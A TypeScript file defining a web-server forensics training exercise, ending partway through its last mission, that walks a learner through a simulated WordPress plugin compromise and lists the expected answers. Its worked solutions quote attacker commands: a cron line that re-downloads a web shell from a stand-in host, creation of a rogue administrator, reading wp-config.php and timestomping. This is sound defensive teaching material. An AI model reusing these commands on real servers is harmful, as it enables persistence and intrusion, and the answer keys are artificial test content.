/**
 * Room "plugin-night": a web-server investigation on the analysis workstation
 * (src/lib/machine), over the evidence from RocketStack's marketing WordPress server
 * rs-mkt-web01 (image "plugin-night", src/lib/missions/machines/pluginNight.ts).
 *
 *   m1  the way in: plugin, route, first successful request       (fields, fields)
 *   m2  the web shell, the attacker's addresses, the commands      (fields, fields)
 *   m3  the rogue administrator, the theme file, the hidden time   (fields, fields)
 *   m4  the cron backdoor, ATT&CK, the finding with cleanup        (fields, fields, report)
 *
 * Every answer below was read off the image with the workstation's own tools;
 * pluginNight.case.test.ts runs those commands and checks they still agree.
 * Mission text never names the site's domain or a real domain other than google.com
 * (the fixture check in missions.integrity.test.ts).
 */
import type { MissionTask } from "../types";

const MENTOR = "Shira Golan, SOC Lead, RocketStack";
const MACHINE = "plugin-night";

const SCANNER_IPS = {
  "192.0.2.45": "192.0.2.45 is a plugin sweep at 01:12: thirty readme.txt files in a row, then one POST to the upload route with no file in it. The plugin answered 400 (no file was sent). It never touched anything inside uploads.",
  "198.51.100.213": "198.51.100.213 tried the same route at 05:20, three times, and got 415 each time: the plugin refused its file type. Another actor who knew the bug, not the one who got in.",
  "203.0.113.9": "203.0.113.9 sent a GET to the route at 06:10. The route only accepts POST, so WordPress answered 404 (no route matches the URL and method). A template scanner checking whether the route exists.",
  "198.51.100.66": "198.51.100.66 is a password guesser on wp-login.php at 04:11: about 140 POSTs, most of them refused with 503 by nginx's rate limit. None of them logged in, and it never touched the plugin.",
  "198.51.100.181": "198.51.100.181 is a customer: a Safari visitor who came from a search, read the pricing page, opened the contact form and attached a phone photo (IMG_3381.jpg) at 01:57. The referer is the contact page, and nothing it sent was ever called afterwards.",
  "192.0.2.10": "192.0.2.10 is rs-mkt-web01's own address (README.txt): WordPress calling itself, for wp-cron.php and, at 03:19:46, to check that the theme edit had not broken the editor page or the home page.",
  "198.51.100.24": "198.51.100.24 is RocketStack's office (README.txt): the marketing manager logging in at 08:31 to edit a blog post.",
  "198.51.100.140": "198.51.100.140 is a WordPress scanner (its user agent says so) enumerating authors and plugin versions at 06:35. Reconnaissance, with no write and no upload.",
} as const;
const scannerTraps = (ips: (keyof typeof SCANNER_IPS)[], item = false) => ips.map(ip => ({ value: ip, say: SCANNER_IPS[ip], ...(item ? { item: true } : {}) }));

// ─── M1. The way in ───────────────────────────────────────────────────────────

export const PLUGIN_NIGHT_M1: MissionTask = {
  type: "mission",
  id: "plugin-night-m1",
  heading: "The Way In: Which Plugin, Which Request",
  mentor: MENTOR,
  machine: MACHINE,
  story: "Shira has the server's evidence mounted on your workstation. \"Every WordPress site on the internet gets probed for plugin bugs all night, so a request to a plugin is not news. A request that WORKED is. Find the component they came through, and the first request that succeeded, to the second.\"",
  objective: "Name the exploited plugin, its version and the route, then the first successful exploit request: time, status code and source address.",
  steps: [
    {
      kind: "fields", id: "plugin", xp: 30,
      prompt: "Which **plugin** was exploited, which **version** is installed, and which **route** (method and path) did the exploit use?",
      fields: [
        {
          id: "plugin", label: "Plugin (slug)", format: "choice",
          options: ["akismet", "hello", "redirection", "starboard-forms", "wordpress-seo", "wp-mail-smtp"],
          accept: ["starboard-forms"],
          coach: "List the plugins with their versions, then look at which plugin's paths are requested in the night's traffic, and which of those requests did not fail.",
          traps: [
            { value: "wordpress-seo", say: "Yoast SEO also has an update waiting, but nothing in the night's traffic calls it beyond its sitemaps, which bots read all day." },
            { value: "akismet", say: "Akismet's readme was requested only by scanners that request thirty readmes in a row. No request to it changed anything." },
            { value: "redirection", say: "Redirection appears only in the scanners' readme sweeps." },
          ],
        },
        {
          id: "version", label: "Installed version", format: "text", accept: ["2.4.1", "re:^v?2\\.4\\.1$"],
          coach: "WP-CLI's plugin list shows the installed version, and whether an update is waiting.",
          traps: [{ value: "2.4.2", say: "2.4.2 is the update WordPress found on Saturday evening (update_version). It was never installed: the site still runs the version before it." }],
        },
        {
          id: "route", label: "Route (method and path)", format: "text", placeholder: "e.g. POST /wp-json/...",
          accept: ["POST /wp-json/starboard-forms/v1/attachments", "/wp-json/starboard-forms/v1/attachments", "re:^(post\\s+)?(https?://[^/]+)?/wp-json/starboard-forms/v1/attachments/?$"],
          coach: "A WordPress REST route is /wp-json/NAMESPACE/ROUTE. Find the plugin's routes in its source (register_rest_route), then the one whose requests in the log include a success from an address that went on to do more.",
          traps: [
            { value: "POST /wp-json/starboard-forms/v1/submit", say: "/submit is the form itself: it takes text fields and sends an email. It never writes a file. The route that stores files is the other one." },
            { value: "/wp-json/starboard-forms/v1/submit", say: "/submit is the form itself: it takes text fields and sends an email. It never writes a file. The route that stores files is the other one." },
            { value: "POST /wp-admin/admin-ajax.php", say: "admin-ajax.php POSTs come later, from a logged-in browser. The way IN came before anyone could log in." },
            { value: "POST /xmlrpc.php", say: "xmlrpc.php took a burst of system.multicall at 05:02 from a guesser who never logged in." },
          ],
        },
      ],
      hint: "WP-CLI on the bench reads the site copy: it lists plugins with versions and pending updates. The plugin's own source says which REST routes it registers and who may call them.",
      where: "`wp --path=var/www/rs-marketing plugin list`, then `grep -rn register_rest_route var/www/rs-marketing/wp-content/plugins/` and read the callback and its permission_callback. In the log, count requests per route: `grep -o 'POST /wp-json/[^ ]*' var/log/nginx/access.log | sort | uniq -c`.",
      try: ["cat README.txt", "wp --path=var/www/rs-marketing plugin list", "grep -rn register_rest_route var/www/rs-marketing/wp-content/plugins/", "grep -o 'POST /wp-json/[^ ]*' var/log/nginx/access.log | sort | uniq -c"],
      worked: "```\n$ wp --path=var/www/rs-marketing plugin list\n| starboard-forms  | active   | available | 2.4.1   | 2.4.2          | off |\n$ grep -n -A3 \"'/attachments'\" .../starboard-forms/includes/class-sbf-rest.php\n'methods'             => WP_REST_Server::CREATABLE,\n'permission_callback' => '__return_true',\n```\n**starboard-forms 2.4.1**, route **POST /wp-json/starboard-forms/v1/attachments**. The handler checks only `$file['type']`, the Content-Type the client wrote into its own upload, then keeps the client's file name, extension included. Anyone may call it (`__return_true`), so anyone can store a `.php` file in uploads by labeling it `image/gif`.",
      debrief: "Two settings make this route dangerous together: `permission_callback => '__return_true'` (no login needed, which a public form does need) and a type check on a value the attacker controls. The fix in 2.4.2 checks the extension and the content (`wp_check_filetype_and_ext`); on nginx, a rule that refuses to run PHP under uploads would have made the bug harmless.",
    },
    {
      kind: "fields", id: "first-success", xp: 35,
      prompt: "The **first successful exploit request**: when did it complete (UTC), what status code did the server return, and which address sent it?",
      fields: [
        {
          id: "time", label: "Time (UTC)", format: "utc", placeholder: "hh:mm:ss", accept: ["2026-11-23 02:41:54", "02:41"], tolerance: 0,
          coach: "Several addresses POST to the route in the night. A success is a 2xx status; then ask which successes came from a real visitor on the contact page and which did not.",
          traps: [
            { value: "01:57", say: "01:57:22 is a customer: a Safari browser with the contact page as referer, attaching a phone photo. Legitimate use of the same route returns the same 201." },
            { value: "01:57:22", say: "01:57:22 is a customer: a Safari browser with the contact page as referer, attaching a phone photo. Legitimate use of the same route returns the same 201." },
            { value: "01:12", say: "01:12:19 is a plugin sweep posting no file at all: 400. It failed." },
            { value: "05:20", say: "05:20 is another actor, refused three times with 415." },
          ],
        },
        {
          id: "status", label: "Status code", format: "int", accept: ["201"], tolerance: 0,
          coach: "In the combined format the status is field 9.",
          traps: [
            { value: "415", say: "415 Unsupported Media Type is the plugin refusing the file type: that request failed. The next one did not." },
            { value: "400", say: "400 is the plugin saying no file was sent: a scanner's empty POST." },
            { value: "200", say: "The upload route answers 201 Created when it stores a file. 200 came afterwards, from the file it stored." },
          ],
        },
        {
          id: "ip", label: "Source address", format: "ip", accept: ["198.51.100.77"],
          coach: "Read field 1 of that line.",
          traps: scannerTraps(["192.0.2.45", "198.51.100.213", "203.0.113.9", "198.51.100.181"]),
        },
      ],
      hint: "Filter the access log to the route, then look at the status codes. Read the referer and user agent of every success: a visitor sending a screenshot looks different from a script.",
      where: "`grep 'starboard-forms/v1/attachments' var/log/nginx/access.log | awk '{print $1, $4, $9, $11, $12}'`. For each 201, look at what the same address did just before and just after: `grep '^ADDRESS ' var/log/nginx/access.log`.",
      try: ["head -3 var/log/nginx/access.log", "grep -c 'starboard-forms/v1/attachments' var/log/nginx/access.log", "awk '{print $9}' var/log/nginx/access.log | sort | uniq -c | sort -nr"],
      worked: "```\n$ grep 'v1/attachments' var/log/nginx/access.log | awk '{print $1, $4, $9, $12}'\n192.0.2.45 [23/Nov/2026:01:12:19 400 \"Mozilla/5.0\n198.51.100.181 [23/Nov/2026:01:57:22 201 \"Mozilla/5.0\n198.51.100.77 [23/Nov/2026:02:41:52 415 \"python-requests/2.32.3\"\n198.51.100.77 [23/Nov/2026:02:41:54 201 \"python-requests/2.32.3\"\n198.51.100.213 [23/Nov/2026:05:20:3x 415 \"Go-http-client/1.1\"  (three times)\n203.0.113.9 [23/Nov/2026:06:10:15 404 ...\n203.0.113.212 [23/Nov/2026:07:19:34 413 ... then 07:20:15 201 (a customer)\n```\n**02:41:54 UTC, 201, from 198.51.100.77.** It read the REST index and the plugin's readme at 02:38, was refused once (415), retried with an image type and got 201, then POSTed to a .php file under uploads one second later. The two other 201s come from browsers on the contact page whose uploads (a .jpg and a .png) were never requested again.",
      debrief: "A status code alone did not separate the attack from a customer: both got 201. What did was the company each request kept: no referer and a Python library as user agent, a failure-then-success two seconds apart, and above all what the address did next. nginx writes the line when the response is sent, so 02:41:54 is when the request finished; for a quick upload that is the same second it was made.",
    },
  ],
};

// ─── M2. The shell ────────────────────────────────────────────────────────────

export const PLUGIN_NIGHT_M2: MissionTask = {
  type: "mission",
  id: "plugin-night-m2",
  heading: "The Shell in the Uploads Folder",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"An upload is only the delivery,\" Shira says. \"What matters is whether they could run it. uploads is meant to hold pictures: nothing in it should ever be asked to execute. Find what they uploaded, who used it, and what they typed into it.\"",
  objective: "Find the web shell and how it shows in the log, name every attacker address, and recover the commands run through it.",
  steps: [
    {
      kind: "fields", id: "shell", xp: 35,
      prompt: "What is the **web shell's path** on the site, how did it show itself in the access log, and which **addresses** belong to the operator who got in (the address whose upload succeeded and every address that requested the uploaded file)?",
      fields: [
        {
          id: "path", label: "Web shell path (URL path or file path)", format: "text",
          accept: ["/wp-content/uploads/starboard-forms/2026/11/img-cache-5c1e.php", "re:^(/cases/plugin-night)?(/var/www/rs-marketing)?/?wp-content/uploads/starboard-forms/2026/11/img-cache-5c1e\\.php$"],
          coach: "Look for requests to a .php file anywhere under wp-content/uploads.",
          traps: [
            { value: "/wp-content/uploads/starboard-forms/2026/11/IMG_3381.jpg", say: "IMG_3381.jpg is the customer's photo from 01:57. `file` says JPEG, and the log never requests it." },
            { value: "/wp-json/starboard-forms/v1/attachments", say: "That is the route the shell was uploaded THROUGH. The shell is the file the route stored." },
          ],
        },
        {
          id: "how", label: "How it showed in the access log", format: "choice",
          options: [
            "POST requests to a .php file inside wp-content/uploads",
            "A GET for a .jpg that returned PHP output",
            "Requests with status 500 from the PHP-FPM pool",
            "A user agent naming a web shell",
          ],
          accept: ["POST requests to a .php file inside wp-content/uploads"],
          coach: "Ask what kind of file the uploads folder should hold, and what request method a page that takes commands receives.",
          traps: [
            { value: "A user agent naming a web shell", say: "The user agents are python-requests and curl: ordinary tools. Nothing in the log names itself." },
            { value: "A GET for a .jpg that returned PHP output", say: "nginx sends .jpg files as static files; it would never run them. The file that ran ends in .php." },
          ],
        },
        {
          id: "ips", label: "Attacker addresses", format: "set", item: "ip", placeholder: "one per line, or comma separated",
          accept: ["198.51.100.77", "203.0.113.140"],
          coach: "One address delivered the file. Then list every address that ever requested it, and check what else those addresses did.",
          traps: scannerTraps(["192.0.2.45", "198.51.100.213", "203.0.113.9", "198.51.100.66", "198.51.100.181", "192.0.2.10", "198.51.100.24", "198.51.100.140"], true),
        },
      ],
      hint: "The uploads folder holds media. A request whose path is under /wp-content/uploads/ and ends in .php is a request to run code from it. Group those requests by address.",
      where: "`awk '$7 ~ /^\\/wp-content\\/uploads\\/.*\\.php/' var/log/nginx/access.log | awk '{print $1}' | sort | uniq -c`. Then `file` and `head -c 300` on what it points to, and `ls -la` of its folder.",
      try: ["grep -c '/wp-content/uploads/' var/log/nginx/access.log", "ls -la var/www/rs-marketing/wp-content/uploads/starboard-forms/2026/11/", "file var/www/rs-marketing/wp-content/uploads/starboard-forms/2026/11/*"],
      worked: "```\n$ awk '$7 ~ /^\\/wp-content\\/uploads\\/.*\\.php/' var/log/nginx/access.log | awk '{print $1}' | sort | uniq -c\n      1 198.51.100.77\n     12 203.0.113.140\n$ file .../starboard-forms/2026/11/img-cache-5c1e.php\nGIF image data, version 89a, 15419 x 28735\n```\n**/wp-content/uploads/starboard-forms/2026/11/img-cache-5c1e.php**, found by **POSTs to a .php file inside uploads**. The attackers: **198.51.100.77** (the exploit and one test call) and **203.0.113.140** (twelve commands, then the wp-admin session). `file` calls it a GIF because its first six bytes are `GIF89a`; `head` shows `<?php` right after them. The error log names it too: a PHP warning on line 3 at 02:41:55, when the test call came without a command.",
      debrief: "A name like img-cache and a GIF header are there to survive a glance and a naive check. The request pattern is what does not lie: POSTs to a script in a folder that only ever serves pictures, from two addresses and nobody else. 192.0.2.10, which appears around the theme edit later, is the server calling itself.",
    },
    {
      kind: "fields", id: "commands", xp: 35,
      prompt: "The operator passed each command URL-encoded in the query string. Decode them: **how many** commands were **sent** through the shell, what was the **first**, which **file** did they read to get the database password, and which command was **killed** before it finished?",
      fields: [
        {
          id: "count", label: "Commands sent through the shell", format: "int", accept: ["12"], tolerance: 0,
          coach: "Count the requests to the shell that carry a ?c= parameter.",
          traps: [
            { value: "13", say: "13 includes the exploit tool's test call at 02:41:55, which carried no command (that is why PHP logged an undefined key on line 3)." },
            { value: "11", say: "One of them ended with 502, but it was still a command sent to the shell: count it." },
          ],
        },
        {
          id: "first", label: "First command", format: "text", accept: ["id"],
          coach: "The first request with a c= parameter, decoded.",
          traps: [{ value: "uname -a", say: "uname -a was the second. The first is the classic one-word check of which user the web server runs as." }],
        },
        {
          id: "creds", label: "File read for the database password", format: "text",
          accept: ["wp-config.php", "re:^(/var/www/rs-marketing/)?wp-config\\.php$"],
          coach: "WordPress keeps the database name, user and password in one file in its root folder.",
        },
        {
          id: "killed", label: "Command that never finished (its program)", format: "text", accept: ["find", "re:^find\\b"],
          coach: "One shell request got a 502. The PHP-FPM log says why.",
          traps: [{ value: "crontab", say: "crontab finished: status 200. Look for the 502, and for PHP-FPM's own message at the same second." }],
        },
      ],
      hint: "In a URL, %20 is a space, %2F a slash, %22 a double quote, %3A a colon, %7C a pipe, %2A an asterisk, %2B a plus. sed can turn them back. The PHP-FPM log records requests it had to kill, with their query string.",
      where: "`grep 'uploads/.*\\.php?c=' var/log/nginx/access.log | awk '{print $4, $9, $7}' | sed -e 's/[^ ]*c=//' -e 's/%20/ /g' -e 's/%2F/\\//g' -e 's/%22/\"/g' -e 's/%3A/:/g' -e 's/%7C/|/g' -e 's/%2A/*/g' -e 's/%2B/+/g'`. Then `cat var/log/php8.1-fpm.log`.",
      try: ["grep -c 'uploads/.*\\.php?c=' var/log/nginx/access.log", "grep 'uploads/.*\\.php' var/log/nginx/access.log | head -3", "grep -v NOTICE var/log/php8.1-fpm.log"],
      worked: "```\nid\nuname -a\nls -la /var/www/rs-marketing\ncat /var/www/rs-marketing/wp-config.php\nwhich wp\nwp user list --role=administrator --path=/var/www/rs-marketing\nwp user create stack-support stack.support@mailbox-relay.example --role=administrator --user_pass=... --path=/var/www/rs-marketing\nfind / -name \"*.sql\" -size +1M        <- 502 at 03:08:41\nls -la /var/www/rs-marketing/wp-content/themes/rocketstack-marketing\ntouch -r .../header.php .../footer.php\necho \"*/15 * * * * curl -fsS http://static-cdn-node.example/k.txt -o .../img-cache-5c1e.php\" | crontab -\ncrontab -l\n```\n**12** commands; the first was **id**; **wp-config.php** gave them the database password; **find** (searching the whole disk for large .sql files) ran past `request_terminate_timeout = 30s`, so PHP-FPM killed the worker: `execution timed out (37.412806 sec), terminating`, and nginx logged `upstream prematurely closed connection` and a 502.",
      debrief: "Commands run through a web shell never pass through an interactive shell, so there is no bash history for www-data (its home, /var/www, has none). The query string in the access log, the PHP-FPM log and the side effects on disk are the record. Here the operator read the database password, created an administrator with WP-CLI, prepared the theme edit, hid a file time and planted a cron job: every later step in this case is in that list.",
    },
  ],
};

// ─── M3. The account and the theme ────────────────────────────────────────────

const THEME_FILES = ["header.php", "footer.php", "functions.php", "inc/tracking.php", "template-parts/customer-card.php", "style.css"];

export const PLUGIN_NIGHT_M3: MissionTask = {
  type: "mission",
  id: "plugin-night-m3",
  heading: "An Administrator Nobody Hired, a Footer Nobody Wrote",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"Marketing says every page looks fine when they open it,\" Shira says. \"Customers who came from a search engine say they landed on a pharmacy shop. So whatever does it is in the page and only fires for some visitors. Find the account they made, the file they changed, where it sends people, and why our file listing still says that file has not changed since last year.\"",
  objective: "Name the rogue administrator and when it was made and used, then the injected theme file, the redirect domain and the file's real change time.",
  steps: [
    {
      kind: "fields", id: "rogue", xp: 35,
      prompt: "Which **administrator account** did the attacker create, when was it **created** (UTC), and when did it first **log in** to wp-admin (UTC)?",
      fields: [
        {
          id: "user", label: "Rogue administrator (user_login)", format: "account", accept: ["stack-support"],
          coach: "List the administrators with their registration times, and compare with the commands you decoded.",
          traps: [
            { value: "pixelharbor-dev", say: "pixelharbor-dev is the agency that built the theme: an administrator since February 2024, and it did nothing last night." },
            { value: "k.marsh", say: "k.marsh is the newest staff account (20 November), an author, created by marketing. Not an administrator." },
            { value: "j.alvarez", say: "j.alvarez is the marketing manager, logging in from the office at 08:31 to edit a post." },
            { value: "rs-webadmin", say: "rs-webadmin is the site's original administrator from 2023." },
          ],
        },
        {
          id: "created", label: "Created (UTC)", format: "utc", placeholder: "hh:mm:ss", accept: ["2026-11-23 03:04:37", "03:04"], tolerance: 0,
          coach: "user_registered is stored in UTC.",
          traps: [{ value: "03:12", say: "03:12 is when it logged in. It was created eight minutes earlier, by a shell command." }],
        },
        {
          id: "login", label: "First wp-admin login (UTC)", format: "utc", placeholder: "hh:mm:ss", accept: ["2026-11-23 03:12:58", "03:12"], tolerance: 0,
          coach: "A successful WordPress login is a POST to wp-login.php answered with a redirect (302). The account's session_tokens meta records the same moment.",
          traps: [
            { value: "08:31", say: "08:31 is the marketing manager, from the office." },
          ],
        },
      ],
      hint: "WP-CLI lists users with user_registered and roles. Login: POST /wp-login.php with status 302. The usermeta of the account (session_tokens) stores the login time as a Unix timestamp, with the IP and the browser.",
      where: "`wp --path=var/www/rs-marketing user list --role=administrator`, then `grep 'POST /wp-login.php' var/log/nginx/access.log | awk '$9 == 302'`. Check with `wp --path=var/www/rs-marketing user meta list <the account> --keys=session_tokens --unserialize` and `date -d @EPOCH`.",
      try: ["wp --path=var/www/rs-marketing user list", "grep -c 'POST /wp-login.php' var/log/nginx/access.log", "wp --path=var/www/rs-marketing user list --role=administrator --fields=user_login,user_registered"],
      worked: "```\n$ wp --path=var/www/rs-marketing user list --role=administrator\n| 9  | stack-support   | stack-support       | stack.support@mailbox-relay.example | 2026-11-23 03:04:37 | administrator |\n$ grep 'POST /wp-login.php' var/log/nginx/access.log | awk '$9 == 302'\n203.0.113.140 - - [23/Nov/2026:03:12:58 +0000] \"POST /wp-login.php HTTP/2.0\" 302 0 ...Firefox/132.0\"\n198.51.100.24 - - [23/Nov/2026:08:31:22 +0000] \"POST /wp-login.php HTTP/2.0\" 302 0 ...\n```\n**stack-support**, created **03:04:37 UTC** (the `wp user create` command finished at 03:04:38 in the access log), first login **03:12:58 UTC** from 203.0.113.140 in Firefox. Its session_tokens hold the same login time (1795403578), the same IP and the same browser; its password hash is the new `$wp$2y$` format, and it already dismissed the theme editor's warning.",
      debrief: "The account was made from the command line, not from the Users screen, so there is no POST to user-new.php to find: only the shell request and the database row. Its name sounds like a vendor's support login and its email sits on an outside mail relay. Three sources agree to the second (the query string, user_registered, session_tokens), which is what makes it a finding rather than a guess.",
    },
    {
      kind: "fields", id: "theme", xp: 40,
      prompt: "Which **theme file** holds the injected script, which **domain** does it send visitors to, and what is that file's real **change time (ctime, UTC)**?",
      fields: [
        {
          id: "file", label: "Injected theme file", format: "choice", options: THEME_FILES, accept: ["footer.php"],
          coach: "The log shows which file the theme editor opened just before a save. stat shows which file's inode changed last night.",
          traps: [
            { value: "header.php", say: "header.php holds the Google Tag Manager snippet marketing added (ticket MKT-412), unchanged since the June 2025 deploy: its mtime, ctime and birth are identical. Its time was COPIED onto another file." },
            { value: "functions.php", say: "functions.php enqueues the theme's CSS and JS and is unchanged since June 2025 (mtime, ctime and birth agree)." },
            { value: "inc/tracking.php", say: "tracking.php keeps UTM parameters in a cookie for the demo form: first-party, unchanged since June 2025." },
          ],
        },
        {
          id: "domain", label: "Redirect domain", format: "domain", accept: ["rx-deals-outlet.example"],
          coach: "The address is base64 inside atob(...). Decode it on the workstation.",
          traps: [{ value: "static-cdn-node.example", say: "static-cdn-node.example is where the server fetches its file from (a later question). Visitors are sent somewhere else." }],
        },
        {
          id: "ctime", label: "Its ctime (UTC)", format: "utc", placeholder: "hh:mm:ss", accept: ["2026-11-23 03:27:12", "03:27"], tolerance: 0,
          coach: "ls -l shows mtime, which can be set by anyone who can write the file. ctime is set by the kernel whenever the inode changes.",
          traps: [
            { value: "03:19", say: "03:19:46 is when the editor SAVED the file (the admin-ajax POST and WordPress's scrape-key loopbacks to the editor and its own home page). Something changed the inode again later: decode the shell commands after 03:19." },
            { value: "03:19:46", say: "03:19:46 is when the editor SAVED the file. Something changed the inode again later: decode the shell commands after 03:19." },
            { value: "2025-06-12 14:03:27", say: "That is the mtime, copied from header.php by touch -r. Look at the Change line, not Modify." },
          ],
        },
      ],
      hint: "Saving in Appearance > Theme File Editor is a POST to admin-ajax.php from theme-editor.php?file=NAME. Before answering it, WordPress fetches the editor page and then its own home page with ?wp_scrape_key= to check the edit. Read the file's end, and stat it.",
      where: "`grep -E 'theme-editor|wp_scrape_key' var/log/nginx/access.log`, then `tail -3 var/www/rs-marketing/wp-content/themes/rocketstack-marketing/footer.php` and `echo BASE64 | base64 -d`. For the times: `stat` the file, or `ls -lc --full-time` its folder.",
      try: ["ls -la var/www/rs-marketing/wp-content/themes/rocketstack-marketing/", "grep -c theme-editor var/log/nginx/access.log", "find var/www -newermt '2026-11-23' -type f"],
      worked: "```\n203.0.113.140 [03:17:41] \"GET /wp-admin/theme-editor.php?file=footer.php&theme=rocketstack-marketing\" 200\n192.0.2.10    [03:19:46] \"GET /wp-admin/theme-editor.php?theme=rocketstack-marketing&file=footer.php&wp_scrape_key=...\" 200 ... \"WordPress/6.8.3; ...\"\n192.0.2.10    [03:19:46] \"GET /?wp_scrape_key=...&wp_scrape_nonce=...\" 200 ... \"WordPress/6.8.3; ...\"\n203.0.113.140 [03:19:47] \"POST /wp-admin/admin-ajax.php\" 200 73 ... theme-editor.php?file=footer.php...\n$ stat footer.php\nModify: 2025-06-12 14:03:27.118430006 +0000\nChange: 2026-11-23 03:27:12.640552310 +0000\n Birth: 2025-06-12 14:03:27.551204381 +0000\n```\n**footer.php**. The script at its end decodes `atob(\"...\")` to https://**rx-deals-outlet.example**/go?s=rs23, and only for visitors whose referrer is a search engine, once a day per browser (a cookie), which is why marketing, typing the address, never sees it. Its ctime is **03:27:12**: the decoded `touch -r header.php footer.php` command at the same second copied header.php's mtime onto it, to the nanosecond.",
      debrief: "Timestomping with touch rewrites mtime and atime, which are just values the owner may set; ctime is the kernel's own record of the inode changing and cannot be set back without changing the clock. That is why `find -newermt` and `ls -l` miss footer.php and `find -newerct` or `stat` catch it. Two files with the same mtime to the nanosecond are a copy, not a coincidence.",
    },
  ],
};

// ─── M4. The cron backdoor, ATT&CK and the finding ────────────────────────────

const CRON_FILES = ["/var/spool/cron/crontabs/www-data", "/etc/crontab", "/etc/cron.d/php", "/etc/cron.d/certbot", "/etc/cron.d/e2scrub_all"];

export const PLUGIN_NIGHT_M4: MissionTask = {
  type: "mission",
  id: "plugin-night-m4",
  heading: "The Door That Reopens Itself",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"Hosting want to delete the PHP file and call it done,\" Shira says. \"Before they do: the shell's timestamps say it was written again this morning, long after the upload. Something on the box keeps putting it back. Find it, map the night to ATT&CK, and give me a finding with the cleanup in the right order.\"",
  objective: "Find the scheduled job that restores the shell, map the case to ATT&CK, and write the finding with ordered cleanup steps.",
  steps: [
    {
      kind: "fields", id: "cron", xp: 35,
      prompt: "Which **crontab** holds the backdoor, how often does it run, which **host** does it download from, and what does it do?",
      fields: [
        { id: "file", label: "Crontab file", format: "choice", options: CRON_FILES, accept: ["/var/spool/cron/crontabs/www-data"],
          coach: "System cron files live in /etc; each user's own crontab lives in /var/spool/cron/crontabs. Compare their times.",
          traps: [
            { value: "/etc/cron.d/php", say: "cron.d/php is the PHP package's session cleaner (09,39 * * * *), dated July 2025." },
            { value: "/etc/cron.d/certbot", say: "cron.d/certbot is the certificate renewal from the certbot package, dated April 2023." },
            { value: "/etc/crontab", say: "/etc/crontab is the stock Ubuntu file with the run-parts lines." },
          ] },
        { id: "every", label: "Runs every ... minutes", format: "int", accept: ["15"], tolerance: 0, coach: "*/N in the minute field means every N minutes." },
        { id: "host", label: "Download host", format: "domain", accept: ["static-cdn-node.example"], traps: [{ value: "rx-deals-outlet.example", say: "rx-deals-outlet.example is where the footer sends visitors. The cron job downloads from a different host." }] },
        { id: "does", label: "What it does", format: "choice",
          options: ["Re-downloads the web shell over the same path", "Pipes a remote script into bash", "Adds the rogue administrator again", "Rewrites footer.php"],
          accept: ["Re-downloads the web shell over the same path"],
          coach: "Read where curl's -o writes.",
          traps: [{ value: "Pipes a remote script into bash", say: "curl -o writes to a file; nothing is piped into a shell. The file it writes is the one you found in uploads." }] },
      ],
      hint: "Per-user crontabs are in var/spool/cron/crontabs. syslog records crontab installs (REPLACE) and every run (CMD); auth.log records each run's PAM session.",
      where: "`ls -la var/spool/cron/crontabs/` and `cat` what is there. Then `grep -E 'crontab|www-data' var/log/syslog | head` and `grep www-data var/log/auth.log | head -4`. `stat` the shell: its Birth and its Modify disagree.",
      try: ["ls -la etc/cron.d var/spool/cron/crontabs", "grep -c 'user www-data' var/log/auth.log", "stat var/www/rs-marketing/wp-content/uploads/starboard-forms/2026/11/img-cache-5c1e.php"],
      worked: "```\n$ cat var/spool/cron/crontabs/www-data\n# (- installed on Mon Nov 23 03:29:40 2026)\n*/15 * * * * curl -fsS http://static-cdn-node.example/k.txt -o /var/www/rs-marketing/wp-content/uploads/starboard-forms/2026/11/img-cache-5c1e.php\n$ grep crontab var/log/syslog\nNov 23 03:29:40 rs-mkt-web01 crontab[...]: (www-data) REPLACE (www-data)\n```\n**/var/spool/cron/crontabs/www-data**, every **15** minutes from 03:30, downloading from **static-cdn-node.example** and **writing the web shell back over its own path**. That is why the shell's Birth is 02:41:54 (the upload) while its Modify and Change are 09:30:02: curl rewrote the same file at the last run before the snapshot.",
      debrief: "Delete the PHP file first and it is back within fifteen minutes, quietly, with a fresh mtime. The order matters: remove the crontab, then the shell, then everything else. A www-data cron session in auth.log is itself a signal: the web server's account has no reason to run scheduled jobs.",
    },
    {
      kind: "fields", id: "attack", xp: 30,
      prompt: "Map the case to MITRE ATT&CK (v19): one ID for each behavior.",
      fields: [
        { id: "exploit", label: "The plugin bug", format: "text", placeholder: "Txxxx", accept: ["T1190"], coach: "The tactic is Initial Access; the server faces the internet.", traps: [{ value: "T1189", say: "T1189 (Drive-by Compromise) is a victim's browser being compromised by a site. Here the attacker exploited the server." }] },
        { id: "shell", label: "The uploaded PHP file", format: "text", placeholder: "Txxxx.xxx", accept: ["T1505.003"], coach: "Server Software Component has a sub-technique for this.", traps: [{ value: "T1505", say: "Name the sub-technique." }] },
        { id: "cmds", label: "Commands run through it", format: "text", placeholder: "Txxxx.xxx", accept: ["T1059.004"], coach: "Command and Scripting Interpreter, on Linux.", traps: [{ value: "T1059", say: "Name the sub-technique for the Unix shell." }] },
        { id: "account", label: "The new WordPress administrator", format: "text", placeholder: "Txxxx(.xxx)", accept: ["T1136", "T1136.001"], coach: "Create Account. ATT&CK's Local Account sub-technique covers accounts configured on a single system or service; the other two are domain and cloud accounts.", traps: [{ value: "T1136.002", say: "T1136.002 is a domain account (Active Directory). stack-support exists only in this site's WordPress database." }, { value: "T1136.003", say: "T1136.003 is a cloud account (an identity provider or cloud tenant). stack-support exists only in this site's WordPress database." }, { value: "T1078", say: "T1078 (Valid Accounts) is using an account that already exists. stack-support was created by the attacker." }] },
        { id: "stomp", label: "The touch -r on footer.php", format: "text", placeholder: "Txxxx.xxx", accept: ["T1070.006"], coach: "Indicator Removal has a sub-technique for changing file times.", traps: [{ value: "T1070", say: "Name the sub-technique." }] },
        { id: "cron", label: "The www-data crontab", format: "text", placeholder: "Txxxx.xxx", accept: ["T1053.003"], coach: "Scheduled Task/Job: Cron.", traps: [{ value: "T1053", say: "Name the cron sub-technique." }] },
      ],
      hint: "One ID per behavior; sub-techniques where one fits.",
      where: "Exploit Public-Facing Application. Server Software Component: Web Shell. Command and Scripting Interpreter: Unix Shell. Create Account (or its Local Account sub-technique). Indicator Removal: Timestomp. Scheduled Task/Job: Cron. Look each one up in the ATT&CK library.",
      worked: "Plugin bug **T1190**; web shell **T1505.003**; commands **T1059.004**; administrator **T1136** or **T1136.001** (ATT&CK's Local Account covers an account on a single system or service, which a WordPress user is; it is neither a domain nor a cloud account); touch -r **T1070.006**; crontab **T1053.003**. Reading wp-config.php for the database password is T1552.001 (Unsecured Credentials: Credentials In Files), and the cron download is also T1105 (Ingress Tool Transfer).",
